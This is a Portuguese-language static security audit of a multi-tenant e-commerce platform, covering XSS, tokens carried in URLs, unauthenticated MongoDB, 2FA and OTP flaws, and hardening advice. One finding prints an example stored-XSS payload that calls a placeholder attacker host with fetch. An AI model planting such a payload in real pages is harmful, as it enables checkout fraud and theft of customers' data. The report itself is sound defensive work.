# Auditoria de Segurança — Flora & Lis

**Data:** 31 de julho de 2026  
**Método:** revisão estática do código-fonte, configurações, infraestrutura, CI/CD e lockfiles; sem exploração contra produção.  
**Referenciais:** OWASP ASVS 4.0.3, OWASP Top 10:2021, OWASP API Security Top 10:2023, CWE, NIST SSDF e controles CIS aplicáveis.

> **Status de remediação:** as correções implementáveis no repositório foram aplicadas após esta fotografia da auditoria. O procedimento operacional e os itens dependentes de infraestrutura estão em `docs/SECURITY_REMEDIATION.md`. As notas abaixo preservam o estado encontrado originalmente para rastreabilidade.

## Sumário executivo

**Nota geral: 72/100.** A base de segurança é acima da média: o isolamento multi-tenant é centralizado e fail-closed, preços são recalculados no servidor, estoque/pedido usam transações, DTOs rejeitam overposting, uploads são decodificados e reencodados, cookies administrativos são `HttpOnly`, o pipeline fixa Actions por SHA e escaneia dependências, segredos e imagens.

Ainda assim, a aplicação não deve ser considerada pronta para um pentest sem corrigir os achados altos. Os riscos dominantes são XSS armazenado na vitrine, credenciais de acesso transportadas em URL, MongoDB de produção sem autenticação e 2FA administrativo que falha para um modo menos seguro. Não encontrei evidência de tenant escape direto nas queries Mongoose revisadas: `tenantScoped()` sobrescreve qualquer `tenantId` fornecido e injeta o tenant em queries e aggregations.

### Distribuição de achados

| Severidade | Quantidade |
|---|---:|
| Crítica | 0 |
| Alta | 4 |
| Média | 6 |
| Baixa | 4 |
| Informativa | 3 |

## Achados

### F-01 — XSS armazenado por encerramento do script JSON-LD

- **Severidade:** Alta — CVSS 3.1 estimado 8.0 (`AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N`)
- **Prioridade:** Corrigir imediatamente
- **CWE:** CWE-79
- **OWASP:** A03:2021 Injection; ASVS V5.3
- **Localização:** `app/(site)/produtos/[slug]/page.tsx:51-76`, função `ProductPage`; `api/src/modules/products/dto/create-product.dto.ts:33-51`, classe `CreateProductDto`

**Explicação.** `product.name` e `product.description` são serializados com `JSON.stringify` e inseridos em `dangerouslySetInnerHTML`. JSON válido pode conter literalmente `</script>`, pois o parser HTML encerra o elemento antes do parser JSON. Os DTOs limitam tamanho, mas não impedem esse conteúdo. O nonce colocado no elemento JSON-LD não protege contra o encerramento do elemento; além disso, a CSP é report-only por padrão (F-02).

**Cenário de exploração.** Um usuário da loja com permissão de gerenciar produtos salva o nome `</script><script>fetch('https://atacante/...')</script>`. Qualquer cliente que visite a página executa o script na origem da loja. Isso permite adulterar checkout, capturar PII digitada e trocar instruções PIX exibidas.

**Impacto.** Clientes podem sofrer fraude e vazamento de dados; lojistas podem ter vendas desviadas; a plataforma enfrenta incidente multi-cliente, dano reputacional e obrigações LGPD.

**Correção.** Escape caracteres perigosos para HTML depois da serialização, no mínimo `<` como `\u003c` (também `>`, `&`, U+2028 e U+2029), usando uma função central testada:

```ts
function safeJsonLd(value: unknown): string {
  return JSON.stringify(value)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029')
}
```

Teste explicitamente payloads com `</script>`, maiúsculas/minúsculas e entidades.

### F-02 — CSP não é aplicada em produção por padrão

- **Severidade:** Alta (agrava F-01) — CVSS contextual 7.1
- **Prioridade:** Corrigir imediatamente
- **CWE:** CWE-693
- **Localização:** `lib/security/content-security-policy.ts:5-10`, função `configuredCspMode`; `docker-compose.prod.yml` (`CSP_MODE: ${CSP_MODE:-report-only}`)

**Explicação.** Ausência de configuração resulta em `report-only`, inclusive com `NODE_ENV=production`. A política apenas gera relatórios e não bloqueia execução. Assim, o controle documentado não é uma barreira contra XSS.

**Cenário de exploração.** O payload do F-01 ou uma futura injeção DOM executa normalmente; somente um relatório é enviado, se a telemetria estiver operacional.

**Impacto.** Aumenta a probabilidade e o alcance de roubo de sessão, fraude de checkout e exposição de PII.

**Correção.** Corrigir primeiro as violações legítimas, tornar `enforce` o default de produção e fazer o entrypoint falhar se `CSP_MODE` não for `enforce`. Manter um curto período report-only apenas durante rollout monitorado.

### F-03 — JWT de impersonação exposto em query string

- **Severidade:** Alta — CVSS 3.1 estimado 8.1 (`AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:H`)
- **Prioridade:** Corrigir imediatamente
- **CWE:** CWE-598
- **Localização:** `app/admin/entrar/route.ts:21-44`, handler `GET`; emissão em `api/src/modules/auth/auth.service.ts`, método `impersonate`

**Explicação.** O token bearer de suporte é recebido como `?t=...`. URLs aparecem em histórico, logs de acesso, observabilidade, screenshots, clipboard e ferramentas intermediárias. O token concede papel `master` durante 15 minutos.

**Cenário de exploração.** Alguém com acesso a logs do Nginx/APM ou ao histórico do operador recupera a URL e a visita antes da expiração, obtendo controle administrativo da loja.

**Impacto.** Alteração de preços, pedidos, PIX, estoque e dados pessoais; fraude financeira e incidente LGPD.

**Correção.** Trocar por código aleatório de uso único, TTL curto (30–60 s), armazenado apenas como hash e consumido atomicamente via `POST`; em seguida definir cookie e invalidar o código. Adicionar `Cache-Control: no-store`, `Referrer-Policy: no-referrer` e nunca retornar bearer tokens em URLs.

### F-04 — MongoDB de produção sem autenticação

- **Severidade:** Alta — CVSS contextual 8.8 (`AV:A/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`)
- **Prioridade:** Corrigir imediatamente
- **CWE:** CWE-306
- **Localização:** `docker-compose.prod.yml:81-112`, serviços `mongo` e `api`

**Explicação.** `mongod` usa `--bind_ip_all`, não ativa `--auth` e a URI não contém credenciais. A porta não é publicada no host, mas qualquer execução obtida em um container da rede Compose, container anexado indevidamente ou processo com acesso à bridge ganha leitura/escrita total.

**Cenário de exploração.** Após SSRF/RCE em qualquer workload interno ou acesso de baixo privilégio ao Docker, o atacante conecta em `mongo:27017`, despeja todas as lojas, altera pedidos e cria usuários administrativos.

**Impacto.** Comprometimento integral de confidencialidade, integridade e disponibilidade; vazamento multi-tenant e alto impacto LGPD.

**Correção.** Habilitar access control, criar usuário de aplicação com privilégio mínimo e usuário separado de backup, usar secrets montados (não URI exposta em argumentos/logs), limitar redes e preferir MongoDB gerenciado com TLS, autenticação, auditoria e HA. Proteger também o keyfile do replica set.

### F-05 — Tokens públicos de pedido são transportados e persistidos em URLs

- **Severidade:** Média — CVSS 3.1 estimado 6.5
- **Prioridade:** Próxima sprint
- **CWE:** CWE-598
- **Localização:** `api/src/modules/orders/orders.controller.ts:130-153`, método `findOne`; `api/src/modules/mail/mail.service.ts:117-118,144-145`; `api/src/modules/orders/abandoned-order.service.ts:70-78`

**Explicação.** O bearer que autoriza leitura de pedido e PIX aparece em `?token=` e é reenviado repetidamente por e-mail. Mesmo com IDs não enumeráveis, a URL completa pode persistir em logs, histórico, ferramentas antispam e encaminhamentos. Não foi identificada expiração ou rotação do `accessToken` do pedido.

**Cenário de exploração.** Um operador de proxy/log ou destinatário de e-mail encaminhado usa o link meses depois para obter nome, endereço, telefone, itens e dados do pagamento.

**Impacto.** Vazamento de PII e hábitos de compra, exposição LGPD e possível facilitação de fraude/social engineering.

**Correção.** Usar token expiráveis e rotacionáveis, armazenar somente hash, trocar o código da URL por cookie restrito e remover a query com redirect imediato; aplicar `no-store` e `no-referrer`. Para clientes autenticados, preferir autorização por propriedade do recurso.

### F-06 — 2FA administrativo falha aberto quando SMTP está ausente

- **Severidade:** Média — CVSS contextual 6.5
- **Prioridade:** Próxima sprint
- **CWE:** CWE-636
- **Localização:** `api/src/modules/auth/auth.service.ts:51-72,103-115`, construtor e `loginAdmin`; `docker-compose.prod.yml` permite `SMTP_HOST` vazio

**Explicação.** `TWO_FACTOR_ENABLED` é verdadeiro por padrão, mas SMTP ausente converte silenciosamente autenticação de dois fatores em login apenas por senha. Uma falha operacional de e-mail, portanto, reduz o nível de segurança esperado.

**Cenário de exploração.** Em um deploy sem SMTP, credenciais obtidas por phishing/reuso dão acesso direto ao painel sem segundo fator.

**Impacto.** Account takeover administrativo e fraude. A mensagem aparece apenas em log de boot, facilmente ignorada.

**Correção.** Em produção, falhar o boot quando 2FA estiver habilitado e a entrega não estiver configurada. Preferir TOTP/WebAuthn com recovery codes, tornando e-mail apenas método de recuperação. Exibir estado de 2FA em health/readiness e alertas.

### F-07 — OTP em texto claro e consumo não atômico

- **Severidade:** Média
- **Prioridade:** Próxima sprint
- **CWE:** CWE-256, CWE-367
- **Localização:** `api/src/modules/auth/auth.service.ts:117-161`, métodos `loginAdmin` e `verifyOtp`

**Explicação.** O código de seis dígitos é persistido em texto claro. A validação faz `findOne` e depois `updateOne`, permitindo duas requisições simultâneas validarem o mesmo OTP antes de `used=true`. O throttle global reduz brute force, mas não corrige exposição no banco nem replay concorrente.

**Cenário de exploração.** Um agente com leitura parcial do Mongo obtém OTPs ativos; duas requisições paralelas com token/código iguais recebem sessões válidas.

**Impacto.** Bypass parcial de 2FA e múltiplas sessões após interceptação.

**Correção.** Armazenar HMAC/hash do código e consumir com um único `findOneAndUpdate({used:false, expiresAt:...}, {$set:{used:true}})`. Vincular tentativas ao usuário/pending token e invalidar após limite baixo.

### F-08 — Senhas mínimas fracas para contas privilegiadas

- **Severidade:** Média
- **Prioridade:** Próxima sprint
- **CWE:** CWE-521
- **Localização:** `api/src/config/env.validation.ts:45-46,79-81`; `lib/validations/auth.ts`; DTOs de usuários/tenant

**Explicação.** O superadmin aceita oito caracteres e alguns fluxos ainda aceitam seis. Comprimento mínimo sem bloqueio de senhas comprometidas não é adequado para controle de uma plataforma multi-tenant.

**Cenário de exploração.** Credential stuffing ou senha curta reutilizada compromete master/superadmin.

**Impacto.** Controle de uma ou todas as lojas.

**Correção.** Mínimo 12–15 caracteres para admins, máximo >= 64, aceitar password managers, checar lista de senhas comprometidas (k-anonymity/offline) e exigir MFA resistente a phishing para superadmin.

### F-09 — Campos e cardinalidade do checkout sem limites superiores consistentes

- **Severidade:** Média
- **Prioridade:** Próxima sprint
- **CWE:** CWE-400
- **Localização:** `api/src/modules/orders/dto/create-order.dto.ts`, `CreateOrderDto`, `AddressDto` e `OrderItemDto`; `lib/validations/checkout.ts`

**Explicação.** `items` possui mínimo, mas não `ArrayMaxSize`; nome, endereço, notas e outros campos não possuem `MaxLength`. O endpoint é público e o checkout faz leituras/processamento por item. O limite padrão do parser reduz o teto, mas ainda permite payloads custosos e documentos excessivos.

**Cenário de exploração.** Requisições distribuídas enviam centenas/milhares de itens pequenos e strings grandes, amplificando consultas, validações e trabalho transacional.

**Impacto.** Latência, consumo de banco/CPU e indisponibilidade de checkout.

**Correção.** Aplicar `ArrayMaxSize` (por exemplo 50), consolidar produtos repetidos, limitar cada string de PII/endereço/notas e configurar limite explícito de body. Testar pior caso e manter rate limiting distribuído.

### F-10 — HTML de e-mail construído com dados não escapados

- **Severidade:** Média
- **Prioridade:** Próxima sprint
- **CWE:** CWE-79 / CWE-116
- **Localização:** `api/src/modules/mail/mail.service.ts:88-100,134-145` e templates equivalentes

**Explicação.** Nome do cliente, nome do produto, nome da loja e outros dados entram diretamente em HTML. Clientes de e-mail modernos removem JavaScript, mas permitem injeção visual, links e conteúdo enganoso.

**Cenário de exploração.** Um comprador usa nome com markup para inserir botão/link falso no e-mail recebido ou encaminhado ao lojista/cliente; conteúdo de catálogo malicioso afeta todos os e-mails daquele produto.

**Impacto.** Phishing na marca, fraude e perda reputacional.

**Correção.** Escapar HTML e atributos em toda variável, construir URLs com `URL`, validar protocolos e adotar template engine com autoescape por padrão.

### F-11 — Ausência de `Cache-Control: no-store` em respostas sensíveis

- **Severidade:** Baixa
- **Prioridade:** Backlog
- **CWE:** CWE-525
- **Localização:** `app/admin/entrar/route.ts`; respostas de login/OTP/reset e pedido público

**Explicação.** Não há política central explícita impedindo armazenamento de respostas autenticadas, tokens e páginas de pedido por browser/proxy. Cookies e fetch `no-store` não garantem headers de resposta para todos os fluxos.

**Correção.** Adicionar middleware/interceptor que emita `Cache-Control: no-store, private`, `Pragma: no-cache` e `Vary` apropriado em auth, admin e pedidos com PII. Criar teste de headers.

### F-12 — Cookies podem ser deliberadamente inseguros em produção

- **Severidade:** Baixa
- **Prioridade:** Backlog
- **CWE:** CWE-614
- **Localização:** `lib/services/session.ts:15-21`, função `isSecureCookie`; `docker-compose.prod.yml`, `COOKIE_SECURE`

**Explicação.** `COOKIE_SECURE=false` é aceito em produção. A documentação trata como fallback HTTP, mas isso converte uma configuração errada em exposição de sessão.

**Correção.** Em produção, rejeitar `COOKIE_SECURE=false` no entrypoint. Staging/dev HTTP devem usar configuração e domínio separados.

### F-13 — Imagens e sidecars usam tags mutáveis/não fixadas por digest

- **Severidade:** Baixa
- **Prioridade:** Backlog
- **CWE:** CWE-829
- **Localização:** `docker-compose.prod.yml` (`mongo:7`, `nginx:1.27-alpine`, `certbot/certbot`); `Dockerfile` e `api/Dockerfile` (`node:22-alpine`)

**Explicação.** O CI fixa Actions e imagens da aplicação por SHA/digest, mas imagens base e operacionais continuam mutáveis. Um rebuild/pull futuro pode obter bytes diferentes sem revisão.

**Correção.** Fixar por digest, automatizar atualização via Renovate/Dependabot, gerar/assinar attestations e verificar assinatura no deploy.

### F-14 — HSTS não cobre subdomínios nem preload

- **Severidade:** Baixa
- **Prioridade:** Backlog
- **Localização:** `nginx/app.https.conf.template`, header `Strict-Transport-Security`

**Explicação.** `max-age=15768000` não inclui `includeSubDomains`; numa plataforma baseada em subdomínios, a primeira visita de cada host permanece mais exposta a downgrade em rede hostil.

**Correção.** Depois de garantir TLS universal, usar ao menos um ano e `includeSubDomains`; considerar `preload` somente após validar todos os subdomínios.

### F-15 — Sentry recebe nome e identificador interno do tenant

- **Severidade:** Informativa
- **Prioridade:** Backlog
- **Localização:** `api/src/common/filters/all-exceptions.filter.ts:95-115`

O filtro não envia corpo, cookies ou headers, o que é positivo, mas adiciona nome e ID do tenant ao contexto do terceiro. Validar DPA, região, retenção e necessidade; preferir identificador pseudonimizado e `beforeSend` defensivo.

### F-16 — Dependências sem advisories conhecidos no momento da revisão

- **Severidade:** Informativa
- **Localização:** `pnpm-lock.yaml`, `api/pnpm-lock.yaml`

`pnpm audit --prod --json` retornou zero advisories nos dois aplicativos em 31/07/2026 (276 dependências web e 219 da API, além de opcionais). Isso é um snapshot, não garantia futura. O CI já executa audit e Trivy.

### F-17 — Controles multi-tenant e checkout avaliados positivamente

- **Severidade:** Informativa
- **Localização:** `api/src/common/tenant-scope.plugin.ts`; `api/src/modules/auth/strategies/jwt.strategy.ts`; `api/src/modules/orders/checkout.service.ts`

O plugin injeta o tenant em todas as operações Mongoose cobertas, inclusive aggregations, e falha sem contexto. O JWT compara `tenantId` com o host resolvido. O checkout ignora preços do cliente e recalcula catálogo, cupom, entrega e PIX no servidor. Não foi encontrada BOLA/IDOR cross-tenant direta nesses caminhos.

## Ranking dos 20 maiores riscos

1. XSS armazenado no JSON-LD.
2. CSP report-only em produção.
3. JWT master de impersonação em URL.
4. MongoDB sem autenticação.
5. Token permanente de pedido em URL/e-mail.
6. 2FA que falha aberto sem SMTP.
7. OTP em claro e consumo não atômico.
8. Política fraca de senha privilegiada.
9. DoS por cardinalidade/tamanho do checkout.
10. Injeção de HTML em e-mails.
11. Falta de `no-store` central em respostas sensíveis.
12. Possibilidade de cookie sem `Secure` em produção.
13. Imagens Docker mutáveis.
14. HSTS sem subdomínios.
15. Dados identificáveis de tenant no Sentry.
16. Ausência de MFA resistente a phishing para superadmin.
17. Segredo HS256 compartilhado entre BFF e API amplia blast radius.
18. MongoDB/backup em nó único (disponibilidade e ransomware).
19. Backup externo é opcional e não há evidência de teste automático de restore.
20. Ausência de DAST/pentest automatizado autenticado no pipeline.

Itens 16–20 são lacunas arquiteturais/hardening, não vulnerabilidades exploráveis confirmadas isoladamente.

## Notas por domínio

| Domínio | Nota | Síntese |
|---|---:|---|
| Autenticação | 70 | JWT restrito a HS256 na API, expiração e revogação admin; lacunas em 2FA/OTP e tokens em URL. |
| Autorização | 84 | Guards globais e RBAC consistentes; superadmin é poder amplo e exige hardening adicional. |
| Multi-tenant | 90 | Plugin fail-closed e binding JWT/host são fortes; manter testes de regressão para schemas novos. |
| Backend/API | 78 | DTO whitelist/forbid e filtros seguros; faltam limites superiores em entradas públicas. |
| Checkout/pagamentos | 84 | Recálculo servidor, idempotência e transações; segredo de leitura do pedido precisa ciclo de vida. |
| Frontend | 58 | XSS JSON-LD real e CSP não aplicada derrubam a nota. |
| Banco | 62 | Bom isolamento lógico/transações; Mongo sem autenticação e single node. |
| Uploads | 90 | Tamanho/pixels/frames limitados, reencode WebP, nome aleatório e prefixo por tenant. |
| Infraestrutura | 66 | TLS/proxy/non-root bons; banco sem auth, tags mutáveis e backup/HA incompletos. |
| DevSecOps | 86 | Actions fixas, audit, Trivy, SBOM/provenance e scan de imagem; falta CodeQL/SAST/DAST e assinatura verificada. |
| Logs/observabilidade | 76 | Redação parcial e erros 500 opacos; revisar PII, URL secrets e política Sentry. |
| LGPD | 72 | Ferramentas de privacidade existem; URLs de pedido e terceiros/retention ainda exigem tratamento. |

## Quick wins (menos de 30 minutos cada)

- Escapar `<`, `>`, `&`, U+2028 e U+2029 no JSON-LD.
- Alterar default do Compose e da função CSP para `enforce` após validar o build.
- Adicionar `Cache-Control: no-store` e `Referrer-Policy: no-referrer` à rota de impersonação e páginas de pedido.
- Reduzir o cookie da impersonação ao TTL real de 15 minutos.
- Rejeitar `COOKIE_SECURE=false` quando `NODE_ENV=production`.
- Adicionar `ArrayMaxSize` a itens e `MaxLength` a campos de checkout/endereço.
- Escapar variáveis nos templates de e-mail.
- Elevar senha mínima de superadmin/master para 12 ou 15 caracteres.
- Fixar imagens Docker atuais por digest.
- Adicionar `includeSubDomains` ao HSTS depois de confirmar cobertura TLS.

## Melhorias arquiteturais

1. **Identidade:** separar chaves/issuers do BFF e API, migrar para chaves assimétricas com `iss`, `aud`, `jti` e rotação; WebAuthn/TOTP obrigatório para privilégios altos.
2. **Impersonação:** workflow de consentimento/auditoria com grant de uso único, escopo explícito, banner persistente, duração curta e revogação imediata.
3. **Dados:** Mongo gerenciado com TLS, RBAC, private network, PITR e auditoria; chaves de aplicação em secret manager/KMS.
4. **Tenant isolation:** teste automático que enumera todos os schemas e falha quando um schema de negócio não usa `tenantScoped`; testes BOLA por par de tenants para cada endpoint.
5. **Segredos de pedido:** capability tokens com hash, TTL, rotação e uso restrito; evitar bearer em query.
6. **Edge:** WAF/rate limiting compartilhado, limites de body/tempo/conexão e CSP enforce.
7. **Supply chain:** CodeQL/Semgrep, assinatura Cosign, verificação no deploy, dependências e imagens fixadas por digest, SLSA provenance.
8. **Resiliência:** Mongo HA, backup externo obrigatório, criptografia e restore drills automatizados.

## Hardening checklist

### Autenticação e sessão

- [ ] Remover tokens de URLs.
- [ ] MFA WebAuthn/TOTP obrigatório para master/superadmin.
- [ ] Tornar OTP hash + consumo atômico + limite por desafio.
- [ ] Política de senhas comprometidas e mínimo forte.
- [ ] Cookies sempre `Secure`, `HttpOnly` quando aplicável e `SameSite` estrito onde possível.
- [ ] `iss`, `aud`, `jti`, rotação de chave e inventário de sessões.
- [ ] Alertas para login anômalo, impersonação e revogação.

### Autorização e tenants

- [ ] Matriz endpoint × papel versionada e testada.
- [ ] Testes negativos cross-tenant para cada CRUD/export/upload/cache.
- [ ] Auditoria de todos os usos de `skipTenantScope` em CI.
- [ ] Aprovação forte para ações destrutivas e mudança de PIX/gateway.
- [ ] Step-up authentication para mudança financeira, usuário master e purge.

### Entrada, frontend e uploads

- [ ] Corrigir JSON-LD e colocar CSP em enforce.
- [ ] Limites máximos em arrays/strings/body e timeouts.
- [ ] Autoescape em e-mails.
- [ ] SRI/allowlist para qualquer script futuro de terceiro.
- [ ] Continuar reencode de uploads; fuzzing de Sharp/formatos.
- [ ] Bucket sem listagem, IAM por prefixo/ação e lifecycle configurado.

### Infra e dados

- [ ] Mongo com auth, TLS, usuário mínimo e rede privada.
- [ ] Backup criptografado, externo, imutável e restore testado.
- [ ] HA/replica set multi-nó e plano de DR com RPO/RTO.
- [ ] Secret manager/KMS e rotação documentada.
- [ ] Imagens por digest, read-only filesystem, drop capabilities e seccomp.
- [ ] Egress allowlist para API/web quando viável.
- [ ] HSTS completo após validação TLS.

### DevSecOps e observabilidade

- [ ] CodeQL/SAST e DAST autenticado.
- [ ] Assinar e verificar imagens/SBOM/provenance no servidor.
- [ ] Branch protection, reviews obrigatórios e ambientes protegidos.
- [ ] Redação central de tokens, queries sensíveis, PII e headers.
- [ ] Sentry `beforeSend`, DPA, região e retenção revisados.
- [ ] Runbooks de incidente, tabletop e contatos LGPD.
- [ ] Retenção e descarte de logs, pedidos, backups e exports definidos.

## Conformidade resumida

| Referencial | Nível estimado | Lacunas principais |
|---|---|---|
| OWASP ASVS L1 | Parcial alto (~82%) | XSS, cache sensível, limites de entrada, tokens em URL. |
| OWASP ASVS L2 | Parcial (~68%) | MFA, lifecycle de sessão/capabilities, criptografia/segregação operacional. |
| OWASP ASVS L3 | Baixo/parcial (~42%) | Autenticação resistente a phishing, controle forte de infraestrutura, verificação formal e pentest. |
| OWASP Top 10 | Parcial alto | A03 (XSS), A05 (configuração), A07 (identidade), A08 (supply chain residual). |
| OWASP API Top 10 | Parcial alto | API4 consumo de recursos; API8 configuração; BOLA mitigada pelo plugin. |
| NIST SSDF | Parcial alto | Pipeline forte; faltam SAST/DAST, threat model formal, assinatura verificada e métricas de remediação. |
| CIS Docker/Linux/Mongo | Parcial | Mongo auth/TLS, digest pinning, capabilities/read-only FS e evidência de hardening do host. |

## Limitações e evidências ausentes

- Não houve pentest dinâmico, fuzzing, teste de concorrência hostil nem acesso a produção.
- Não foram auditados configuração real de cloud/IAM/S3, security groups, DNS/CDN/WAF, host EC2, `.env` de produção, políticas GHCR/GitHub, Sentry, SMTP ou Mercado Pago.
- Não foi possível confirmar criptografia/imutabilidade dos backups, restore real, retenção LGPD, DPA e processos humanos.
- `pnpm audit` cobre advisories publicados no registry, não zero-days nem todos os componentes do SO; os scans Trivy do CI não foram reproduzidos contra imagens construídas nesta revisão.
- A nota mede o código/configuração presente e não substitui ASVS verification completa nem pentest independente.
